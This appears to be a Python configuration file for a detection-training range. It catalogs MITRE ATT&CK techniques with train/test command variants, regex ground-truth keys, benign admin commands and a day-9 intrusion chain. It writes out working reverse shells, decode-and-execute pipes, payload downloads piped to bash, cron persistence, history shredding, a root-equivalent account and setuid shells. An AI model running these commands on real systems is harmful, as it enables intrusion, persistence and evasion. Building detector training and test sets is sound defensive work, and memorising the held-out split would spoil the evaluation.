"""Attack catalog and 10-day curriculum for the BLINDSPOT range.

Every technique has several variants (different tools or spellings of the same attack).
Odd-numbered variants are TRAIN (BLINDSPOT may learn from them); even-numbered variants are
TEST (hidden from AutoFix, they measure whether learning generalises).

`key` is the ground truth: a regex over CommandLine that marks the event(s) that embody the
technique. Other programs the attack happens to start (e.g. `id` inside a decoded payload)
are context, not labelled. Everything runs inside the isolated target container.
"""
from __future__ import annotations

ATTACKER = "10.66.0.66"
B64 = "aWQ7IHVuYW1lIC1h"  # "id; uname -a"

TECHNIQUES: dict[str, dict] = {
    "T1059.004": {"name": "Unix shell: reverse shell", "tactic": "execution", "variants": [
        {"cmd": f"bash -c 'bash -i >& /dev/tcp/{ATTACKER}/4444 0>&1'", "key": r"/dev/tcp/"},
        {"cmd": f"python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"{ATTACKER}\",4444));"
                f"[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn(\"/bin/sh\")'", "key": r"socket.*connect|pty\.spawn"},
        {"cmd": f"rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc {ATTACKER} 4444 > /tmp/f",
         "key": r"mkfifo|nc \S+ 4444|/bin/sh -i"},
        {"cmd": f"socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{ATTACKER}:4444", "key": r"socat"},
        {"cmd": f"perl -e 'use Socket;$i=\"{ATTACKER}\";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));"
                "if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");"
                "open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'", "key": r"perl -e|/bin/sh -i"},
        {"cmd": f"bash -c 'exec 5<>/dev/tcp/{ATTACKER}/4444; cat <&5 | while read l; do $l 2>&5 >&5; done'",
         "key": r"/dev/tcp/"},
    ]},
    "T1140": {"name": "Decode payload and execute", "tactic": "defense_evasion", "variants": [
        {"cmd": f"echo {B64} | base64 -d | bash", "key": r"^base64 -d"},
        {"cmd": f"echo {B64} | base64 --decode | sh", "key": r"^base64 --decode"},
        {"cmd": f"python3 -c \"import base64,os;os.system(base64.b64decode('{B64}').decode())\"", "key": r"b64decode"},
        {"cmd": f"bash -c \"$(echo {B64} | base64 -d)\"", "key": r"^base64 -d"},
        {"cmd": f"echo {B64} | openssl base64 -d | bash", "key": r"openssl base64 -d", "needs": "openssl"},
        {"cmd": f"echo {B64} | base64 -di | bash", "key": r"^base64 -di"},
    ]},
    "T1105": {"name": "Ingress tool transfer", "tactic": "command_and_control", "variants": [
        {"cmd": f"curl -s http://{ATTACKER}:8080/payload.sh -o /tmp/payload.sh", "key": r"^curl "},
        {"cmd": f"wget -q http://{ATTACKER}:8080/payload.sh -O /dev/shm/.p", "key": r"^wget "},
        {"cmd": f"curl -fsSL http://{ATTACKER}:8080/payload.sh | bash", "key": r"^curl "},
        {"cmd": f"python3 -c \"import urllib.request as u;u.urlretrieve('http://{ATTACKER}:8080/payload.sh','/var/tmp/.p')\"",
         "key": r"urlretrieve"},
        {"cmd": f"wget -q -O- http://{ATTACKER}:8080/payload.sh | sh", "key": r"^wget "},
        {"cmd": f"curl -s -o /tmp/.cache_upd http://{ATTACKER}:8080/payload.sh && chmod +x /tmp/.cache_upd && /tmp/.cache_upd",
         "key": r"^curl |^/tmp/\.cache_upd"},
    ]},
    "T1053.003": {"name": "Scheduled task: cron", "tactic": "persistence", "variants": [
        {"cmd": "(crontab -l 2>/dev/null; echo '*/5 * * * * /tmp/payload.sh') | crontab -", "key": r"^crontab -$"},
        {"setup": "echo '*/5 * * * * /tmp/payload.sh' > /tmp/c.txt", "cmd": "crontab /tmp/c.txt", "key": r"^crontab /tmp"},
        {"setup": "echo '*/5 * * * * /tmp/payload.sh' > /tmp/c.txt", "cmd": "crontab -u ops /tmp/c.txt", "key": r"^crontab -u"},
        {"setup": "echo '* * * * * root /tmp/payload.sh' > /tmp/c2", "cmd": "cp /tmp/c2 /etc/cron.d/sysupdate",
         "key": r"/etc/cron\.d/", "cleanup": "rm -f /etc/cron.d/sysupdate"},
    ]},
    "T1070.003": {"name": "Clear command history", "tactic": "defense_evasion", "variants": [
        {"setup": "touch /root/.bash_history", "cmd": "rm -f /root/.bash_history", "key": r"bash_history"},
        {"setup": "touch /root/.bash_history", "cmd": "shred -u /root/.bash_history", "key": r"bash_history"},
        {"setup": "touch /root/.bash_history", "cmd": "ln -sf /dev/null /root/.bash_history", "key": r"bash_history"},
        {"setup": "touch /root/.bash_history", "cmd": "truncate -s 0 /root/.bash_history", "key": r"bash_history"},
    ]},
    "T1136.001": {"name": "Create local account", "tactic": "persistence", "variants": [
        {"cmd": "useradd -M svc_upd", "key": r"^useradd", "cleanup": "userdel svc_upd"},
        {"cmd": "adduser --disabled-password --gecos '' --no-create-home svc_upd2", "key": r"^adduser|^useradd",
         "cleanup": "userdel svc_upd2"},
        {"cmd": "useradd -o -u 0 -M toor", "key": r"^useradd", "cleanup": "userdel toor"},
        {"cmd": "/usr/sbin/useradd -M -s /bin/bash backup2", "key": r"useradd", "cleanup": "userdel backup2"},
    ]},
    "T1548.001": {"name": "Setuid / setgid", "tactic": "privilege_escalation", "variants": [
        {"setup": "cp /bin/bash /tmp/.sh1", "cmd": "chmod u+s /tmp/.sh1", "key": r"^chmod", "cleanup": "rm -f /tmp/.sh1"},
        {"setup": "cp /bin/bash /tmp/.sh2", "cmd": "chmod 4755 /tmp/.sh2", "key": r"^chmod", "cleanup": "rm -f /tmp/.sh2"},
        {"setup": "cp /bin/bash /tmp/.sh3", "cmd": "chmod g+s /tmp/.sh3", "key": r"^chmod", "cleanup": "rm -f /tmp/.sh3"},
        {"cmd": "install -m 4755 /bin/bash /var/tmp/.sh4", "key": r"^install -m 4", "cleanup": "rm -f /var/tmp/.sh4"},
    ]},
    "T1082": {"name": "System information discovery", "tactic": "discovery", "variants": [
        {"cmd": "uname -a", "key": r"^uname"},
        {"cmd": "cat /etc/os-release", "key": r"os-release"},
        {"cmd": "cat /proc/version", "key": r"/proc/version"},
        {"cmd": "lscpu", "key": r"^lscpu"},
    ]},
    "T1110.003": {"name": "Password spraying over SSH", "tactic": "credential_access", "spray": True, "variants": [
        {"users": ["ops", "noc", "admin", "root"], "password": "Winter2026!"},
        {"users": ["ops", "noc", "admin", "oracle"], "password": "Summer2026!"},
    ]},
}

# Ordinary admin activity on the same host: labelled benign, it measures false positives.
BENIGN = [
    "ls -la /etc", "ps aux", "df -h", "cat /etc/hostname", "id", "uptime", "free -m",
    "crontab -l", "base64 /etc/hostname", "tar czf /tmp/etc-backup.tgz /etc/hostname /etc/hosts",
    "find /var/log -name '*.log' -mtime -1", "grep -c ops /etc/passwd", "python3 -c 'print(42)'",
    "curl -s -o /dev/null http://127.0.0.1:9/ || true", "ss -tln", "ip -br addr", "du -sh /var/log",
    "chmod 640 /tmp/etc-backup.tgz", "sha256sum /etc/passwd", "date -u",
]

# Day -> techniques practised that day. Day 9 is a full chain, test only. Day 10 is the review.
CURRICULUM = {
    1: ["T1059.004"], 2: ["T1140"], 3: ["T1105"], 4: ["T1053.003"], 5: ["T1070.003"],
    6: ["T1136.001"], 7: ["T1548.001"], 8: ["T1082", "T1110.003"], 9: ["chain"], 10: [],
}

# Day 9: one intrusion end to end on the core host, never seen in training.
CHAIN = [
    ("T1110.003", {"spray": {"users": ["noc", "ops"], "password": "Winter2026!"}}),
    ("T1105", {"cmd": f"wget -q http://{ATTACKER}:8080/payload.sh -O /var/tmp/.upd", "key": r"^wget "}),
    ("T1140", {"cmd": f"echo {B64} | base64 -d | sh", "key": r"^base64 -d"}),
    ("T1053.003", {"setup": "echo '*/10 * * * * /var/tmp/.upd' > /tmp/c3", "cmd": "crontab /tmp/c3", "key": r"^crontab /tmp"}),
    ("T1059.004", {"cmd": f"python3 -c 'import socket,subprocess;s=socket.socket();s.connect((\"{ATTACKER}\",4444));"
                          "subprocess.call([\"/bin/sh\",\"-i\"],stdin=s.fileno(),stdout=s.fileno(),stderr=s.fileno())'",
                   "key": r"socket.*connect"}),
    ("T1070.003", {"setup": "touch /root/.bash_history", "cmd": "shred -u /root/.bash_history", "key": r"bash_history"}),
]


def split_of(index: int) -> str:
    """variant 1, 3, 5 -> train ; 2, 4, 6 -> test."""
    return "train" if index % 2 == 1 else "test"
